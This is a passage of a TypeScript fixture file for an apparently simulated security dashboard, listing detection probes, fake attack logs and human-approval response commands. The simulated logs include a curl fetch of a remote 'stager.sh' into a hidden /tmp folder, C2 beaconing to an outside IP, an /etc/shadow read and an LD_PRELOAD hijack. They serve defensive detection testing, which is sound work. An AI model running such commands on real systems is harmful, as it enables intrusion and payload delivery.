    latencyMs: 5.1,
    mitre: 'AML.T0048',
    shapFeatures: [
      { feature: 'population_stability_idx', value: '0.18 < 0.25', weight: 0.06 },
    ],
    reasoning: {
      fr: 'Indice PSI stable sous le seuil de recalibrage (0,25).',
      en: 'Population Stability Index (0.18) remains safely below retraining trigger (0.25).',
      ar: 'مؤشر استقرار التوزيع PSI عند 0.18 دون حد إعادة التدريب (0.25).',
    },
  },
  {
    id: 'PRB-34',
    domain: 'soar_governance',
    name: {
      fr: 'Confidentialité & Pseudonymisation PII',
      en: 'Log Privacy & PII Minimization',
      ar: 'حماية الخصوصية وتعمية المعرفات PII',
    },
    target: 'privacy-filter:edge',
    score: 0.06,
    status: 'NOMINAL',
    severity: 'low',
    governanceTag: 'HITL',
    latencyMs: 1.3,
    mitre: 'GDPR / 18-07',
    shapFeatures: [
      { feature: 'pii_redaction_ratio', value: '100%', weight: 0.01 },
    ],
    reasoning: {
      fr: 'Identifiants utilisateurs pseudonymisés localement avant stockage analytique.',
      en: 'User identifiers pseudonymized locally at ingestion for privacy protection.',
      ar: 'تعمية معرفات المستخدمين محلياً قبل التحليل لحماية الخصوصية.',
    },
  },
  {
    id: 'PRB-35',
    domain: 'soar_governance',
    name: {
      fr: 'Chaîne d’Audit SHA-256 SOAR / HITL',
      en: 'SOAR / HITL Audit Chain Hash',
      ar: 'سلامة سجل التدقيق SHA-256',
    },
    target: '/var/log/aegis-audit',
    score: 0.10,
    status: 'NOMINAL',
    severity: 'low',
    governanceTag: 'SOAR',
    latencyMs: 1.7,
    mitre: 'M1047',
    shapFeatures: [
      { feature: 'audit_merkle_valid', value: 'verified', weight: 0.02 },
    ],
    reasoning: {
      fr: 'Intégrité cryptographique du journal d’audit des actions SOAR et HITL vérifiée.',
      en: 'Cryptographic hash chain across all SOAR and HITL audit decisions verified.',
      ar: 'تم التحقق من سلامة السلسلة التشفيرية لسجل قرارات SOAR و HITL.',
    },
  },
];

const DOMAIN_LOG_SOURCE: Record<ProbeDomain, LogEvent['source']> = {
  nlp_logs: 'auditd',
  entropy_auth: 'sshd',
  dl_malware: 'kernel',
  lstm_chains: 'kernel',
  soar_governance: 'soar',
};

const DOMAIN_ENGINE_TAG: Record<ProbeDomain, string> = {
  nlp_logs: 'NLP-Drain3',
  entropy_auth: 'Entropy-Auth',
  dl_malware: 'DL-Autoencoder',
  lstm_chains: 'BiLSTM-Seq',
  soar_governance: 'SOAR-HITL',
};

const SPECIFIC_PROBE_RAW_LOGS: Record<string, string> = {
  'PRB-07':
    'Dec  1 08:14:07 prod-ai-tissemsilt-01 auditd: EXECVE a0="curl" a1="-fsSL" a2="http://194.169.175.88/stager.sh" a3="-o/tmp/.sysd/init.sh" [PRB-07]',
  'PRB-08':
    'Dec  1 08:14:08 prod-ai-tissemsilt-01 sshd[48129]: error: maximum authentication attempts exceeded for root from 185.220.101.47 port 44918 ssh2 [PRB-08]',
  'PRB-09':
    'Dec  1 08:14:09 prod-ai-tissemsilt-01 sshd[48195]: Accepted password for svc_ml from 185.220.101.47 port 45011 ssh2 (dt_entropy=0.08 bits) [PRB-09]',
  'PRB-15':
    'type=EXECVE msg=audit(1733040868.904:924): a0="/tmp/.sysd/poly_agent" a1="--obfuscate=aes" entropy=7.84bits/B [PRB-15]',
  'PRB-16':
    'Dec  1 08:14:16 prod-ai-tissemsilt-01 kernel: [eBPF-probe] pid=48219 comm="kworker" exe="/tmp/.sysd/poly_agent" dst=194.169.175.88:8443 [PRB-16]',
  'PRB-22':
    'Dec  1 08:14:22 prod-ai-tissemsilt-01 kernel: [BiLSTM-Seq] Chain 3/3 matched: SSH brute-force -> svc_ml auth -> /tmp/.sysd staging [PRB-22]',
  'PRB-23':
    'Dec  1 08:14:23 prod-ai-tissemsilt-01 kernel: [BiLSTM-Seq] Outbound encrypted C2 beacon -> 194.169.175.88:8443 (period=30.0s ±0.02) [PRB-23]',
  'PRB-29':
    'Dec  1 08:14:29 prod-ai-tissemsilt-01 soar-hitl[2104]: [HITL Gate] Hold prod-ai-tissemsilt-01 quarantine awaiting analyst approval [PRB-29]',
};

export function buildProbeTestEvent(
  probe: SecurityProbe,
  seqIndex: number,
  timestampOverride?: string
): LogEvent {
  const sec = String((seqIndex % 59) + 1).padStart(2, '0');
  const timestamp = timestampOverride ?? `08:14:${sec}`;
  const severity: LogEvent['severity'] =
    probe.status === 'ACTIVE THREAT'
      ? 'critical'
      : probe.status === 'ANOMALY WATCH'
        ? 'warn'
        : probe.status === 'AI CONTAINED'
          ? 'action'
          : 'info';
  const stage: LogEvent['stage'] =
    probe.status === 'ACTIVE THREAT'
      ? 'critical'
      : probe.status === 'ANOMALY WATCH'
        ? 'suspicious'
        : probe.status === 'AI CONTAINED'
          ? 'contained'
          : 'nominal';

  const defaultRawLog = `Dec  1 ${timestamp} prod-ai-tissemsilt-01 ${DOMAIN_LOG_SOURCE[probe.domain]}: [${DOMAIN_ENGINE_TAG[probe.domain]}] ${probe.id} target=${probe.target} score=${probe.score.toFixed(2)} status=${probe.status} [${probe.mitre}]`;

  return {
    id: `evt-${probe.id.toLowerCase()}-${seqIndex}`,
    probeId: probe.id,
    timestamp,
    source: DOMAIN_LOG_SOURCE[probe.domain],
    severity,
    rawLog: SPECIFIC_PROBE_RAW_LOGS[probe.id] ?? defaultRawLog,
    anomalyScore: probe.score,
    stage,
    mitreTags: [`${probe.id} · ${probe.mitre}`],
    shapFeatures: probe.shapFeatures,
    reasoning: probe.reasoning,
    playbook: probe.playbook,
  };
}

export const PROBE_SWEEP_LOGS: LogEvent[] = INITIAL_PROBES.map((probe, idx) =>
  buildProbeTestEvent(probe, idx)
);

export const SCENARIO_TARGET_PROBES: Record<AttackScenarioId, string[]> = {
  ssh_polymorphic: ['PRB-07', 'PRB-08', 'PRB-09', 'PRB-10', 'PRB-15', 'PRB-16', 'PRB-22', 'PRB-23'],
  dns_c2: ['PRB-04', 'PRB-23', 'PRB-25', 'PRB-26'],
  priv_esc: ['PRB-03', 'PRB-19', 'PRB-20', 'PRB-24'],
};

export const SCENARIO_STREAM_LOGS: Record<AttackScenarioId, LogEvent[]> = {
  ssh_polymorphic: [
    {
      id: 'sc-ssh-1',
      probeId: 'PRB-08',
      timestamp: '08:15:01',
      source: 'sshd',
      severity: 'warn',
      rawLog:
        'Dec  2 08:15:01 prod-ai-tissemsilt-01 sshd[49210]: Failed password for root from 185.220.101.47 port 51022 ssh2 [PRB-08/PRB-09]',
      anomalyScore: 0.79,
      stage: 'suspicious',
      mitreTags: ['T1110 · Brute Force', 'PRB-08', 'PRB-09'],
      shapFeatures: INITIAL_PROBES[7].shapFeatures,
      reasoning: INITIAL_PROBES[7].reasoning,
      playbook: INITIAL_PROBES[7].playbook,
    },
    {
      id: 'sc-ssh-2',
      probeId: 'PRB-15',
      timestamp: '08:15:03',
      source: 'auditd',
      severity: 'critical',
      rawLog:
        'type=EXECVE msg=audit(1733127303.118:1042): a0="/tmp/.sysd/poly_agent" a1="--obfuscate=aes" a2="--c2=194.169.175.88:8443" [PRB-15/PRB-16]',
      anomalyScore: 0.97,
      stage: 'critical',
      mitreTags: ['T1027 · Polymorphic Zero-Day', 'PRB-15', 'PRB-16'],
      shapFeatures: INITIAL_PROBES[14].shapFeatures,
      reasoning: INITIAL_PROBES[14].reasoning,
      playbook: INITIAL_PROBES[14].playbook,
    },
  ],
  dns_c2: [
    {
      id: 'sc-dns-1',
      probeId: 'PRB-04',
      timestamp: '08:15:10',
      source: 'kernel',
      severity: 'warn',
      rawLog:
        'Dec  2 08:15:10 coredns-01 [eBPF-dns] TXT query qname=9f8a7c3d11b4.c2-relay.darknet.tld entropy=4.48 [PRB-04]',
      anomalyScore: 0.84,
      stage: 'suspicious',
      mitreTags: ['T1071.004 · DNS Tunneling', 'PRB-04'],
      shapFeatures: INITIAL_PROBES[3].shapFeatures,
      reasoning: INITIAL_PROBES[3].reasoning,
      playbook: {
        command: 'iptables -I OUTPUT -d 91.240.118.22 -j DROP && rndc flush',
        targetIp: '91.240.118.22',
        targetPid: '3188',
        targetBinary: '/usr/bin/coredns-agent',
      },
    },
    {
      id: 'sc-dns-2',
      probeId: 'PRB-23',
      timestamp: '08:15:12',
      source: 'kernel',
      severity: 'critical',
      rawLog:
        'Dec  2 08:15:12 nat-gw-01 [AEGIS-LSTM] Periodic C2 beacon 169.254.169.254 SSRF + egress +4.1σ [PRB-23/PRB-26]',
      anomalyScore: 0.92,
      stage: 'critical',
      mitreTags: ['T1071.001 · C2 Beacon', 'T1552.005 · SSRF'],
      shapFeatures: [
        { feature: 'c2_beacon_periodicity', value: '30.00s ±0.02', weight: 0.41 },
        { feature: 'dns_ngram_entropy', value: '4.48 bits', weight: 0.29 },
        { feature: 'imds_ssrf_probe', value: '169.254.169.254', weight: 0.21 },
      ],
      reasoning: {
        fr: 'Corrélation LSTM : balisage C2 périodique combiné à une tentative d’exfiltration DNS et SSRF métadonnées.',
        en: 'LSTM correlation: deterministic C2 beaconing paired with high-entropy DNS tunneling and IMDS SSRF.',
        ar: 'ارتباط LSTM: اتصال دوري بمركز التحكم C2 متزامن مع نفق DNS ومحاولة SSRF.',
      },
      playbook: {
        command: 'iptables -I OUTPUT -d 91.240.118.22 -j DROP && cilium policy enforce strict-egress',
        targetIp: '91.240.118.22',
        targetPid: '3188',
        targetBinary: 'api-pod:egress',
      },
    },
  ],
  priv_esc: [
    {
      id: 'sc-priv-1',
      probeId: 'PRB-03',
      timestamp: '08:15:20',
      source: 'auditd',
      severity: 'warn',
      rawLog:
        'type=SYSCALL msg=audit(1733127320.412:1189): syscall=257 comm="sudo" name="/etc/shadow" uid=1004 euid=0 [PRB-03/PRB-24]',
      anomalyScore: 0.86,
      stage: 'critical',
      mitreTags: ['T1548.003 · Sudoers', 'T1003.008 · /etc/shadow'],
      shapFeatures: INITIAL_PROBES[2].shapFeatures,
      reasoning: INITIAL_PROBES[2].reasoning,
      playbook: {
        command: 'usermod -L svc_ml && pkill -KILL -u svc_ml',
        targetIp: '10.24.2.19',
        targetPid: '50112',
        targetBinary: '/usr/bin/sudo',
      },
    },
    {
      id: 'sc-priv-2',
      probeId: 'PRB-19',
      timestamp: '08:15:23',
      source: 'kernel',
      severity: 'critical',
      rawLog:
        'Dec  2 08:15:23 prod-ai-tissemsilt-01 kernel: [eBPF-LSM] ptrace PTRACE_ATTACH pid=50112 -> sshd + LD_PRELOAD attempt [PRB-19/PRB-20]',
      anomalyScore: 0.95,
      stage: 'critical',
      mitreTags: ['T1055.008 · ptrace', 'T1574.006 · LD_PRELOAD'],
      shapFeatures: [
        { feature: 'ptrace_attach_target', value: 'sshd (PID 1102)', weight: 0.43 },
        { feature: 'ld_preload_override', value: '/tmp/.libhook.so', weight: 0.34 },
        { feature: 'shadow_read_uid1004', value: 'EACCES', weight: 0.18 },
      ],
      reasoning: {
        fr: 'Tentative critique d’élévation de privilèges : injection ptrace ciblant sshd et préchargement LD_PRELOAD.',
        en: 'Critical privilege escalation chain: ptrace attachment to sshd coupled with LD_PRELOAD library hijack.',
        ar: 'سلسلة تصعيد صلاحيات حرجة: محاولة حقن ptrace في sshd مقترنة باختطاف LD_PRELOAD.',
      },
      playbook: {
        command: 'kill -9 50112 && usermod -L svc_ml && rm -f /tmp/.libhook.so',
        targetIp: '10.24.2.19',
        targetPid: '50112',
        targetBinary: '/tmp/.libhook.so',
      },
    },
  ],
};

export const INITIAL_HITL_QUEUE: HitlQueueItem[] = [
  {
    id: 'hitl-admin-login',
    probeIds: ['PRB-08', 'PRB-09', 'PRB-10'],
    tier: 'hitl_mandatory',
    severity: 'critical',
    title: {
      fr: 'Connexion admin inhabituelle (svc_ml / force brute SSH)',
      en: 'Unusual Admin Login (svc_ml / SSH brute-force)',
      ar: 'تسجيل دخول إداري غير معتاد (svc_ml / هجوم SSH)',
    },
    riskReason: {
      fr: 'Entropie temporelle bot (0,08 bits) suivie d’une connexion par mot de passe sur svc_ml.',
      en: 'Bot-regular inter-arrival entropy (0.08 bits) followed by password login on svc_ml.',
      ar: 'إنتروبيا زمنية آلية (0.08 بت) متبوعة بدخول بكلمة مرور على svc_ml.',
    },
    target: 'svc_ml · 185.220.101.47',
    command: 'iptables -I INPUT -s 185.220.101.47 -j DROP && usermod -L svc_ml',
    timestamp: '08:14:22',
    status: 'pending',
  },
  {
    id: 'hitl-isolate-server',
    probeIds: ['PRB-07', 'PRB-15', 'PRB-16', 'PRB-22', 'PRB-23', 'PRB-29'],
    tier: 'hitl_mandatory',
    severity: 'critical',
    title: {
      fr: 'Isolation serveur critique (prod-ai-tissemsilt-01 · charge polymorphe)',
      en: 'Critical Server Isolation (prod-ai-tissemsilt-01 · Polymorphic C2)',
      ar: 'عزل الخادم الحرج (prod-ai-tissemsilt-01 · حمولة متعددة الأشكال)',
    },
    riskReason: {
      fr: 'Exécution /tmp/.sysd/poly_agent (entropie 7,84 bits/B) + chaîne LSTM vers C2 :8443.',
      en: 'Obfuscated /tmp/.sysd/poly_agent execution (7.84 bits/B) + LSTM chain to C2 :8443.',
      ar: 'تشغيل /tmp/.sysd/poly_agent (إنتروبيا 7.84) مع سلسلة LSTM نحو C2 :8443.',
    },
    target: 'prod-ai-tissemsilt-01 · PID 48219 (:8443)',
    command:
      'iptables -I OUTPUT -d 194.169.175.88 -p tcp --dport 8443 -j DROP && kill -9 48219 && rm -rf /tmp/.sysd',
    timestamp: '08:14:31',
    status: 'pending',
  },
];

export const SCENARIO_HITL_ITEMS: Record<AttackScenarioId, HitlQueueItem[]> = {
  ssh_polymorphic: INITIAL_HITL_QUEUE,
  dns_c2: [
    {
      id: 'hitl-dns-c2-egress',
      probeIds: ['PRB-04', 'PRB-23', 'PRB-25'],
      tier: 'soar_auto_eligible',
      severity: 'high',
      title: {
        fr: 'Blocage tunnel DNS & balise C2 (91.240.118.22)',
        en: 'DNS Tunnel & C2 Beacon Drop (91.240.118.22)',
        ar: 'حظر نفق DNS وإشارة C2 (91.240.118.22)',
      },
      riskReason: {
        fr: 'Entropie TXT élevée (4,48 bits) et périodicité C2 détectée par LSTM.',
        en: 'High TXT n-gram entropy (4.48 bits) paired with deterministic LSTM C2 beacon.',
        ar: 'إنتروبيا TXT مرتفعة (4.48 بت) مقترنة بإشارة C2 دورية عبر LSTM.',
      },
      target: 'coredns-01 · 91.240.118.22',
      command: 'iptables -I OUTPUT -d 91.240.118.22 -j DROP && rndc flush',
      timestamp: '08:15:10',
      status: 'pending',
    },
    {
      id: 'hitl-ssrf-pod-isolate',
      probeIds: ['PRB-26'],
      tier: 'hitl_mandatory',
      severity: 'critical',
      title: {
        fr: 'Isolation Pod API critique (SSRF 169.254.169.254)',
        en: 'Critical API Pod Isolation (SSRF 169.254.169.254)',
        ar: 'عزل حاوية API الحرجة (SSRF 169.254.169.254)',
      },
      riskReason: {
        fr: 'Sonde IMDS métadonnées cloud depuis un pod applicatif en production.',
        en: 'Cloud metadata IMDS probe originating from production API workload.',
        ar: 'محاولة استعلام بيانات السحابة من حاوية تطبيق إنتاجية.',
      },
      target: 'api-pod:egress · 169.254.169.254',
      command: 'cilium policy enforce strict-egress --pod api-pod',
      timestamp: '08:15:12',
      status: 'pending',
    },
  ],
  priv_esc: [
    {
      id: 'hitl-priv-esc-lock',
      probeIds: ['PRB-03', 'PRB-24'],
      tier: 'hitl_mandatory',
      severity: 'critical',
      title: {
        fr: 'Verrouillage compte privilégié (sudo / lecture /etc/shadow)',
        en: 'Privileged Account Lockout (sudo / /etc/shadow)',
        ar: 'قفل حساب الامتيازات (sudo / /etc/shadow)',
      },
      riskReason: {
        fr: 'Arguments NLP suspects sur sudo suivis d’un accès à /etc/shadow.',
        en: 'Anomalous sudo NLP tokens followed by denied /etc/shadow access.',
        ar: 'معاملات sudo شاذة متبوعة بمحاولة قراءة /etc/shadow.',
      },
      target: 'svc_ml (uid=1004) · PID 50112',
      command: 'usermod -L svc_ml && kill -9 50112',
      timestamp: '08:15:20',
      status: 'pending',
    },
    {
      id: 'hitl-kernel-quarantine',
      probeIds: ['PRB-19', 'PRB-20'],
      tier: 'hitl_mandatory',
      severity: 'critical',
      title: {
        fr: 'Quarantaine intégrité noyau (tentative LD_PRELOAD)',
        en: 'Kernel Integrity Quarantine (LD_PRELOAD Attempt)',
        ar: 'حجر سلامة النواة (محاولة LD_PRELOAD)',
      },
      riskReason: {
        fr: 'Tentative LD_PRELOAD dans /tmp/.libhook.so sur l’hôte critique.',
        en: 'LD_PRELOAD shared-library hijack detected via /tmp/.libhook.so.',
        ar: 'رصد محاولة حقن مكتبة عبر LD_PRELOAD من /tmp/.libhook.so.',
      },
      target: 'prod-ai-tissemsilt-01 · /tmp/.libhook.so',
      command: 'rm -f /tmp/.libhook.so && quarantine prod-ai-tissemsilt-01',
      timestamp: '08:15:23',
      status: 'pending',
    },
  ],
};
